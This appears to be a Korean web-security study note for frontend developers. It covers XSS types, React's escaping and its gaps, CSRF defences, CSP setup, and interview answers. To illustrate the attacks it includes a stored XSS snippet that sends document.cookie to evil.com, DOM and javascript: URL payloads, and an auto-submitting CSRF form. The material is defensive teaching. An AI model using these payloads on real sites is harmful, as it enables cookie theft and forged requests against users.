# Day 59: 보안 — XSS, CSRF 방어, CSP 실전 설정

> 📎 CS Day 67 (네트워크 보안) 연결

## 핵심 질문
> **React에서 XSS를 방어하는 내장 메커니즘과 한계는?**

React는 JSX에서 문자열을 렌더링할 때 자동으로 HTML 이스케이핑을 수행하여 대부분의 XSS를 방지한다. 그러나 `dangerouslySetInnerHTML`, `href="javascript:..."`, 서버 사이드 렌더링 시 직접 삽입된 데이터 등은 이스케이핑이 적용되지 않아 여전히 취약하다.

---

## 1. XSS (Cross-Site Scripting)

### XSS 유형

| 유형 | 설명 | 예시 |
|------|------|------|
| Stored XSS | 악성 스크립트가 서버 DB에 저장되어 다른 사용자에게 전달 | 게시판 댓글에 `<script>` 삽입 |
| Reflected XSS | URL 파라미터의 악성 코드가 서버 응답에 반영 | `?q=<script>alert(1)</script>` |
| DOM-based XSS | 클라이언트 JS가 DOM을 조작할 때 발생 | `innerHTML = location.hash` |

### 공격 예시

```html
<!-- Stored XSS: 게시판 댓글 -->
<div class="comment">
  좋은 글이네요!<script>fetch('https://evil.com/steal?cookie='+document.cookie)</script>
</div>

<!-- DOM-based XSS -->
<script>
  document.getElementById('output').innerHTML = location.hash.slice(1);
  // URL: https://example.com#<img src=x onerror=alert(1)>
</script>
```

### React의 자동 이스케이핑

React는 JSX 내 표현식을 렌더링할 때 자동으로 이스케이핑한다.

```tsx
function Comment({ text }: { text: string }) {
  // ✅ 안전: React가 자동으로 이스케이핑
  // "<script>alert(1)</script>" → "&lt;script&gt;alert(1)&lt;/script&gt;"
  return <div>{text}</div>;
}
```

**이스케이핑 대상 문자:**
```
< → &lt;
> → &gt;
& → &amp;
" → &quot;
' → &#x27;
```

### dangerouslySetInnerHTML의 위험

```tsx
// ❌ 위험: 사용자 입력을 직접 삽입
function UnsafeComment({ html }: { html: string }) {
  return <div dangerouslySetInnerHTML={{ __html: html }} />;
}

// ✅ 안전: DOMPurify로 정화 후 삽입
import DOMPurify from 'dompurify';

function SafeComment({ html }: { html: string }) {
  const clean = DOMPurify.sanitize(html);
  return <div dangerouslySetInnerHTML={{ __html: clean }} />;
}
```

### React에서도 취약한 경우들

```tsx
// ❌ href에 javascript: 프로토콜
function Link({ url }: { url: string }) {
  return <a href={url}>클릭</a>;
  // url = "javascript:alert(document.cookie)" → XSS 발생
}

// ✅ 방어: 프로토콜 검증
function SafeLink({ url }: { url: string }) {
  const safeUrl = url.startsWith('http://') || url.startsWith('https://') ? url : '#';
  return <a href={safeUrl}>클릭</a>;
}
```

```tsx
// ❌ SSR에서 직접 데이터 삽입
function ServerPage({ data }: { data: string }) {
  return (
    <script dangerouslySetInnerHTML={{
      __html: `window.__DATA__ = ${JSON.stringify(data)}`
      // data에 </script> 포함 시 XSS
    }} />
  );
}

// ✅ 방어: serialize-javascript 사용
import serialize from 'serialize-javascript';

function SafeServerPage({ data }: { data: string }) {
  return (
    <script dangerouslySetInnerHTML={{
      __html: `window.__DATA__ = ${serialize(data)}`
    }} />
  );
}
```

### DOMPurify 활용

```typescript
import DOMPurify from 'dompurify';

// 기본 사용
const clean = DOMPurify.sanitize('<img src=x onerror=alert(1)>');
// 결과: '<img src="x">' (onerror 제거됨)

// 허용 태그 제한
const strict = DOMPurify.sanitize(dirty, {
  ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'a', 'p'],
  ALLOWED_ATTR: ['href', 'target'],
});
```

---

## 2. CSRF (Cross-Site Request Forgery)

### 공격 원리

```
1. 사용자가 bank.com에 로그인 (세션 쿠키 저장)
2. 사용자가 evil.com 방문
3. evil.com의 숨겨진 폼이 bank.com으로 요청 전송
4. 브라우저가 자동으로 bank.com 쿠키를 포함하여 전송
5. bank.com은 정상 요청으로 인식 → 송금 실행
```

```html
<!-- evil.com의 공격 코드 -->
<form action="https://bank.com/transfer" method="POST" id="attack">
  <input type="hidden" name="to" value="attacker" />
  <input type="hidden" name="amount" value="1000000" />
</form>
<script>document.getElementById('attack').submit();</script>
```

### 방어 1: SameSite 쿠키

```
Set-Cookie: session=abc123; SameSite=Strict; Secure; HttpOnly
```

| SameSite 값 | 동작 |
|-------------|------|
| `Strict` | 다른 사이트에서의 모든 요청에 쿠키 미포함 (링크 클릭 포함) |
| `Lax` (기본값) | GET 네비게이션은 허용, POST/PUT 등은 차단 |
| `None` | 모든 크로스 사이트 요청에 쿠키 포함 (Secure 필수) |

### 방어 2: CSRF 토큰

```typescript
// 서버: 토큰 발급
app.get('/csrf-token', (req, res) => {
  const token = crypto.randomUUID();
  req.session.csrfToken = token;
  res.json({ csrfToken: token });
});

// 서버: 토큰 검증 미들웨어
app.use((req, res, next) => {
  if (['POST', 'PUT', 'DELETE'].includes(req.method)) {
    const token = req.headers['x-csrf-token'];
    if (token !== req.session.csrfToken) {
      return res.status(403).json({ error: 'Invalid CSRF token' });
    }
  }
  next();
});
```

```typescript
// 프론트엔드: 요청 시 토큰 포함
const csrfToken = await fetch('/csrf-token').then(r => r.json());

fetch('/api/transfer', {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json',
    'X-CSRF-Token': csrfToken.csrfToken,
  },
  body: JSON.stringify({ to: 'friend', amount: 50000 }),
});
```

### SPA에서의 CSRF

SPA는 대부분 JSON API + Authorization 헤더를 사용하므로 전통적 CSRF에 덜 취약하다. 그러나 쿠키 기반 인증을 사용한다면 여전히 CSRF 방어가 필요하다.

```
쿠키 기반 인증 → CSRF 방어 필수 (SameSite + CSRF 토큰)
토큰 기반 인증 (Authorization 헤더) → CSRF 자체가 불가능 (브라우저가 자동 전송하지 않음)
```

---

## 3. CSP (Content Security Policy)

### CSP란?

브라우저에게 "이 페이지에서 허용하는 리소스 출처"를 알려주는 보안 정책. 허용되지 않은 출처의 스크립트/스타일/이미지 등을 차단하여 XSS 피해를 최소화한다.

### 기본 설정

```
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: https:; font-src 'self'; connect-src 'self' https://api.example.com
```

| 지시어 | 설명 |
|--------|------|
| `default-src` | 다른 지시어가 없을 때의 기본 정책 |
| `script-src` | JavaScript 출처 제한 |
| `style-src` | CSS 출처 제한 |
| `img-src` | 이미지 출처 제한 |
| `connect-src` | fetch/XHR/WebSocket 대상 제한 |
| `frame-src` | iframe 출처 제한 |

### Nonce 기반 CSP

인라인 스크립트를 허용하되, 서버가 생성한 nonce가 일치하는 것만 실행한다.

```typescript
// 서버: 요청마다 nonce 생성
app.use((req, res, next) => {
  const nonce = crypto.randomBytes(16).toString('base64');
  res.locals.nonce = nonce;
  res.setHeader('Content-Security-Policy', `script-src 'nonce-${nonce}' 'strict-dynamic'`);
  next();
});
```

```html
<!-- nonce가 일치하는 스크립트만 실행됨 -->
<script nonce="abc123randomvalue">
  console.log('허용된 스크립트');
</script>

<!-- nonce가 없으면 차단됨 -->
<script>
  console.log('차단됨!');
</script>
```

### Next.js에서 CSP 설정

```typescript
// next.config.js
const securityHeaders = [
  {
    key: 'Content-Security-Policy',
    value: "default-src 'self'; script-src 'self' 'unsafe-eval'; style-src 'self' 'unsafe-inline';",
  },
];

module.exports = {
  async headers() {
    return [{ source: '/(.*)', headers: securityHeaders }];
  },
};
```

```typescript
// middleware.ts — nonce 기반 (App Router)
import { NextResponse } from 'next/server';

export function middleware(request: Request) {
  const nonce = Buffer.from(crypto.randomUUID()).toString('base64');
  const csp = `script-src 'self' 'nonce-${nonce}' 'strict-dynamic'; style-src 'self' 'nonce-${nonce}';`;

  const response = NextResponse.next();
  response.headers.set('Content-Security-Policy', csp);
  response.headers.set('x-nonce', nonce);
  return response;
}
```

### 실전 CSP 헤더 예시

```
# 개발 환경 (느슨하게)
Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-eval'; style-src 'self' 'unsafe-inline'; connect-src 'self' http://localhost:*

# 프로덕션 (엄격하게)
Content-Security-Policy: default-src 'none'; script-src 'self' 'nonce-{random}'; style-src 'self'; img-src 'self' https://cdn.example.com; connect-src 'self' https://api.example.com; font-src 'self'; base-uri 'self'; form-action 'self'; frame-ancestors 'none'
```

### Report-Only 모드로 테스트

```
# 차단하지 않고 위반만 보고 (배포 전 테스트용)
Content-Security-Policy-Report-Only: default-src 'self'; report-uri /csp-report
```

```typescript
// 위반 보고 수집 엔드포인트
app.post('/csp-report', express.json({ type: 'application/csp-report' }), (req, res) => {
  console.log('CSP 위반:', req.body['csp-report']);
  res.sendStatus(204);
});
```

---

## 📝 정리

```
XSS 방어:
  - React 자동 이스케이핑 → 대부분의 XSS 차단
  - dangerouslySetInnerHTML → DOMPurify 필수
  - href="javascript:" → 프로토콜 검증 필수
  - SSR 데이터 삽입 → serialize-javascript 사용

CSRF 방어:
  - SameSite=Lax 쿠키 (기본값, 대부분 충분)
  - 쿠키 인증 시 CSRF 토큰 추가
  - Authorization 헤더 방식은 CSRF 면역

CSP 설정:
  - default-src 'none'에서 시작하여 필요한 것만 허용
  - nonce 기반으로 인라인 스크립트 제어
  - Report-Only로 먼저 테스트 후 적용
```

---

## 면접 질문 & 답변

### Q1. Stored XSS, Reflected XSS, DOM-based XSS의 차이는?

**Stored XSS**는 악성 스크립트가 서버 DB에 저장되어 해당 페이지를 방문하는 모든 사용자에게 실행된다. 게시판 댓글에 `<script>` 태그를 삽입하는 것이 대표적이다. **Reflected XSS**는 URL 파라미터에 포함된 악성 코드가 서버 응답에 그대로 반영되어 실행된다. 피해자가 조작된 링크를 클릭해야 발동한다. **DOM-based XSS**는 서버를 거치지 않고 클라이언트 JavaScript가 `location.hash`나 `innerHTML`을 통해 DOM을 직접 조작할 때 발생한다. SPA에서 가장 주의해야 할 유형이다.

### Q2. CSP(Content Security Policy)란 무엇이고, XSS 방어에 어떻게 도움이 되는가?

CSP는 HTTP 응답 헤더로 브라우저에게 허용하는 리소스 출처를 알려주는 보안 정책이다. `script-src 'self'`로 설정하면 외부 도메인의 스크립트 실행이 차단되어, XSS로 주입된 외부 스크립트가 동작하지 않는다. 인라인 스크립트도 기본적으로 차단되며, 필요한 경우 nonce 기반으로 서버가 생성한 일회성 토큰이 일치하는 스크립트만 허용한다. `Report-Only` 모드로 먼저 테스트하여 정상 기능이 차단되지 않는지 확인한 후 적용하는 것이 안전하다.

### Q3. React에서 dangerouslySetInnerHTML을 사용해야 할 때 어떻게 안전하게 처리하는가?

마크다운 렌더링이나 CMS에서 받은 HTML 콘텐츠를 표시할 때 `dangerouslySetInnerHTML`이 필요할 수 있다. 이때 반드시 DOMPurify 라이브러리로 HTML을 정화(sanitize)한 후 삽입한다. `DOMPurify.sanitize(html)`은 `<script>`, `onerror` 같은 위험한 태그와 속성을 제거하고 안전한 HTML만 남긴다. `ALLOWED_TAGS`와 `ALLOWED_ATTR` 옵션으로 허용할 태그와 속성을 명시적으로 제한하면 더 안전하다.

---

## 핵심 질문에 대한 답변

> **React에서 XSS 방어 내장 메커니즘과 한계**

React는 JSX에서 `{변수}`로 문자열을 렌더링할 때 자동으로 HTML 이스케이핑을 수행한다. `<`, `>`, `&`, `"`, `'` 같은 특수 문자를 HTML 엔티티(`&lt;`, `&gt;` 등)로 변환하여, 사용자 입력에 `<script>alert(1)</script>`가 포함되어도 텍스트로만 표시되고 스크립트로 실행되지 않는다. 이것이 React의 핵심 XSS 방어 메커니즘이다.

그러나 이 자동 이스케이핑이 적용되지 않는 경우가 있다.

첫째, **`dangerouslySetInnerHTML`** — 이름 자체가 경고하듯, 전달된 HTML 문자열을 이스케이핑 없이 그대로 DOM에 삽입한다. 사용자 입력이 포함된 HTML을 정화 없이 넣으면 XSS가 발생한다.

둘째, **`href`에 `javascript:` 프로토콜** — `<a href={userInput}>`에서 `userInput`이 `javascript:alert(document.cookie)`이면 클릭 시 스크립트가 실행된다. React는 href 값을 이스케이핑하지 않으므로 프로토콜 검증이 필요하다.

셋째, **SSR에서 직접 데이터 삽입** — `<script>` 태그 안에 `JSON.stringify(data)`를 넣을 때, data에 `</script>` 문자열이 포함되면 스크립트 태그가 조기 종료되어 XSS가 가능하다. `serialize-javascript` 라이브러리로 안전하게 직렬화해야 한다.

따라서 React의 자동 이스케이핑에 의존하되, 위 세 가지 예외 상황에서는 DOMPurify, 프로토콜 검증, serialize-javascript 같은 추가 방어를 반드시 적용해야 한다.